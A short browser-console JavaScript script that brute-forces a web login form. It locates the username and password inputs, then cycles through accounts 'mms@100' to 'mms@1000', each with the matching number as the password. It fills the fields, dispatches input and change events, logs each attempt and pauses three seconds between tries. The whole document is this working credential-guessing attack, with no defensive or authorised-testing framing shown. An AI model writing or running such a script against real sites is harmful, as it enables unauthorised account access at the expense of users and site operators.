async function checkCredentials() {
    for (let i = 100; i <= 1000; i++) {
        // Find inputs by placeholder text or position
        let inputs = document.querySelectorAll('input[type="text"], input[type="password"]');
        let userInput = null;
        let passInput = null;

        // Loop through inputs on the page to find the right ones
        inputs.forEach(input => {
            let placeholder = input.getAttribute('placeholder') || '';
            if (placeholder.toLowerCase().includes('user') || input.value.startsWith('mms@')) {
                userInput = input;
            }
            if (placeholder.toLowerCase().includes('password') || input.className.includes('pwd')) {
                passInput = input;
            }
        });

        // Fallback: target by order if placeholders aren't caught
        if (!userInput) userInput = document.querySelector('input[maxlength="128"]:not([type="password"])');
        if (!passInput) passInput = document.querySelector('input[type="password"]');

        if (!userInput || !passInput) {
            console.log("Could not find input fields.");
            break;
        }

        userInput.value = "mms@" + i;
        passInput.value = i;

        userInput.dispatchEvent(new Event('input', { bubbles: true }));
        userInput.dispatchEvent(new Event('change', { bubbles: true }));
        passInput.dispatchEvent(new Event('input', { bubbles: true }));
        passInput.dispatchEvent(new Event('change', { bubbles: true }));

        console.log(`Testing: mms@${i} / ${i}`);

        await new Promise(resolve => setTimeout(resolve, 3000));
    }
    console.log("Scan finished.");
}

checkCredentials();